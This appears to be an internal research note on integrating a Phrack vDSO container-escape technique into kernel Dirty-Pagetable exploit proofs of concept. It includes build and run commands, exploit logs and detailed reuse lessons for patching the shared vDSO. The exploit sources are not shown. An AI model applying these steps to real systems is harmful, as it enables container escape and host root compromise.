# vDSO container escape (Phrack #73) — assessment and integration

Reference: andersonc0d3, *Escaping from a Docker container through vDSO*,
Phrack #73 (2026-11-17):
<https://phrack.org/issues/73/escaping-from-a-docker-container-through-vdso>

## 1. The technique in one page

The vDSO is a kernel-provided ELF mapped read-only into every process. Unlike almost
everything else a container can see, its **physical page is shared with the initial
namespace**. The article uses that as a target for a page-table primitive:

1. Reclaim a freed slab page as a leaf page table (the usual Dirty-Pagetable step).
2. Make sure a virtual range you control is backed by that leaf page table.
3. Move the vDSO into that range with `mremap(MREMAP_FIXED)` or
   `arch_prctl(ARCH_MAP_VDSO_64)` and fault it in. The kernel fills your PTE with the
   vDSO's physical page — **you do not need to know the vDSO's physical address or
   defeat KASLR**.
4. Flip the PTE's R/W bit with the weak primitive (the article's arbitrary increment).
5. Overwrite the vDSO code with a position-independent payload. Every process on the
   host maps the same physical page, so a host root process that calls the patched
   entry executes your code.

It is memory-only: no host file write, no kernel `core_pattern`/`modprobe_path` global,
and no filesystem write-back side effects.

## 2. Does it apply to our kernels?

Tested with the `vmm`/Firecracker test server (AMD Zen 2, 4-level paging).

| Kernel | `arch_prctl(ARCH_MAP_VDSO_64)` | `mremap` of vDSO | `mprotect(RW)` on vDSO |
|---|---|---|---|
| `security-kernel` 6.12.87 | `-1 EINVAL` (no `CONFIG_CHECKPOINT_RESTORE`) | works | `-1 EINVAL` |
| `ip6frag-kernel` 6.12.87 | works, returns 8192 | works | `-1 EINVAL` |
| `kasan-kernel-6.12` | not tested | not tested | not tested |

Binary confirmation of the config difference: the static `prctl_map_vdso` symbol is **absent**
from `security-kernel` and **present** in `ip6frag-kernel` (that helper only exists under
`CONFIG_CHECKPOINT_RESTORE`).

`CONFIG_MSEAL_SYSTEM_MAPPINGS` is **off** on these kernels, so `mremap` is not blocked.
The important consequence is that **`mremap` is the portable path** for our builds;
`arch_prctl` only works on kernels that enable `CONFIG_CHECKPOINT_RESTORE` (the
`ip6frag-kernel` does, the `security-kernel` does not).

`mremap` also works unprivileged inside a default Docker container
(`--cap-drop=ALL -u 1000:1000`); the relocated vDSO keeps its ELF magic and its PTE
points at the same physical page. Unprivileged `/proc/self/pagemap` hides the PFN, as
expected; root can see it.

Evidence: `evidence/probe-security.log`, `evidence/probe-ip6frag.log`,
`evidence/probe-docker.log`.

## 3. What was integrated

### 3.1 Working reference: CVE-2026-53362 (`ip6frag-kernel`, 4-level)

`CVE-2026-53362/poc/` is a restored **4-level port** of the IPv6-fraggap
Dirty-Pagetable escape. The original `exploit/` directory was caught by the repo's
`exploit` gitignore pattern and was not committed; this port rebuilds it from
`reference/` and adds a `--vdso` mode.

```sh
# on the test server
cd CVE-2026-53362/poc && make        # ip6frag_escape + vdso_victim

sudo vmm create vdso-ctr --kernel ip6frag-kernel --image security-rootfs \
     --cpus 2 --memory 2048
sudo vmm start vdso-ctr
# copy both binaries in, then:
setsid /tmp/vdso_victim >/tmp/victim.log 2>&1 </dev/null &
docker run -d --name vdsoexp --cap-drop=ALL --network none --user 1000:1000 \
  -v /tmp/ip6frag_escape:/x/ip6frag_escape:ro alpine \
  sh -c 'sleep 2; /x/ip6frag_escape --vdso'
# host proof (created by the root victim executing the shared vDSO):
ls -l /ESCAPE-PROOF        # -rw-r--r-- 1 root root 10
cat /ESCAPE-PROOF          # VDSO-ROOT
```

The exploit's own output (`evidence/ctr-vdso.log`) shows the relocation and the R/W
flip:

```
[*] vDSO: relocating to 0x7f84003fe000 (controlled leaf-PT slot 510)
[*] vDSO: controlled PTE[510]=0x2542025 present=1 rw=0
[*] vDSO: flipped R/W bit -> PTE[510]=0x2542027
[*] vDSO: controlled PTE[511]=0x2543025 present=1 rw=0
[*] vDSO: flipped R/W bit -> PTE[511]=0x2543027
[*] vDSO: __vdso_getcpu entry patched with jmp -> cave 0x1a20
```

Host-mode run (unprivileged `nobody` process + root victim):
`evidence/host-vdso-getcpu.log`. A `time()`-entry variant that demonstrates glibc's
normal `time()` call is in `evidence/host-vdso-time.log`; it also works but disturbs
unrelated host daemons during the test.

### 3.2 WIP page-table exploit: DiagSpill (CVE-2026-74469)

`work_in_progress/CVE-2026-74469/poc/vdso_phys.h` is a reusable win condition for a
**2 MiB physical-memory window**. It scans every 4 KiB page for the vDSO ELF, parses
the in-image dynsym, and patches `__vdso_getcpu` with a jump to a PIC payload placed
after all ELF sections (offset `0x1a20` on this image). The physical window is already
writable, so no `mremap`/PTE flip is needed; the technique's value here is the *target*
(the shared vDSO) rather than the relocation trick.

Enable it with `DIAGSPILL_VDSO=1`:

```sh
DIAGSPILL_VDSO=1 DIAGSPILL_ALLOW_ANY=1 python3 diagspill_adapted.py
```

`configured_source()` prepends the header and injects the win-condition hooks; the
compile flag is added by `build_exploit()`. The isolated scanner/patch logic passes on a
dumped vDSO image (`vdso_phys_test.c`):

```
read 8192 bytes, placed at window+0x3000
diagspill_vdso_patch -> 1
entry[0xed0] = e9 (expect e9)
jmp target = 0x1a20
cave bytes: 50 51 52 56 (expect 50 51 52 56)
RESULT: PASS
```

DiagSpill is still blocked on the **same** issue as before: the SCTP overflow lands on
memcg/swap state instead of the page-table reservoir, so no window opens and the new
win condition is never reached. The vDSO path is ready for the placement fix; it does
not change that blocker.

## 4. Practical lessons (important for reuse)

- **Destination must stay inside a live mapping.** `mremap(MREMAP_FIXED)` unmaps the
  destination range. If the destination is the only mapping in its 2 MiB region, the
  kernel frees the leaf PTE page you are trying to keep. Point it at 2 pages inside a
  larger mapped region (the 53362 port uses slots 510/511 of its 2 MiB VR region, above
  the window pool).
- **Fault and flip both pages.** The vDSO text is 2 pages; code caves and the ELF
  section table live in the second page. Each page has its own PTE.
- **Do not derive the cave from `.text`/symbol sizes.** On 6.12.87
  `__vdso_getrandom` has cold code past its `st_size`; an "end of .text" cave at 0x1390
  overwrote it and made every Go process (including `docker`) crash. Use the padding
  after *all* sections (0x1a20 here).
- **Patch one low-traffic entry and restore it.** Patching two adjacent entries
  overlaps them and lands the CPU mid-instruction. Patching `time()` works but disturbs
  host daemons; `__vdso_getcpu` is quiet. Keep the original 5 bytes and restore them
  after the proof.
- **Modern glibc may not use the vDSO for `sched_getcpu()`** (rseq/`getcpu` syscall).
  The victim in `poc/vdso_victim.c` parses the vDSO ELF and calls `__vdso_getcpu`
  directly, which is what libc would do; this makes the trigger deterministic.
- **After `mremap`, libc's cached vDSO pointers are stale.** Do not call
  `gettimeofday`/`clock_gettime` from the exploit after relocating; the 53362 port only
  uses raw memory operations and `write`/`stat` afterwards.
- `mprotect(PROT_WRITE)` on the vDSO returns `EINVAL`; the PTE flip really is needed.
- The 53362 port still emits `BUG: Bad rss-counter state` during teardown (pre-existing
  Dirty-Pagetable accounting, also present in the original chain). Use disposable VMs;
  reboot after a run.

## 5. Files

```
work_in_progress/VDSO_ESCAPE/
  probe_vdso.c              standalone relocation probe (maps/mprotect/arch/mremap/into/dump)
  evidence/
    probe-security.log      security-kernel: arch=EINVAL, mremap works
    probe-ip6frag.log       ip6frag-kernel: arch works, mremap works
    probe-docker.log        unprivileged Docker: mremap works
    host-vdso-getcpu.log    host-mode escape, __vdso_getcpu
    host-vdso-time.log      host-mode escape, __vdso_time
    ctr-vdso.log            unprivileged-container escape output
CVE-2026-53362/poc/
  IPV6_FRAG_ESCAPE.c        4-level-capable port + --vdso mode
  pagemap.c/.h              4/5-level page-table walk
  vdso_tool.c/.h            reusable relocation / symbol / cave / patch helper
  vdso_payload.S            115-byte PIC payload (writes /ESCAPE-PROOF)
  vdso_victim.c             root process that calls __vdso_getcpu directly
  Makefile                  builds ip6frag_escape + vdso_victim
work_in_progress/CVE-2026-74469/poc/
  vdso_phys.h               physical-window scanner/patcher (DiagSpill)
  vdso_phys_test.c          unit test (PASS)
```
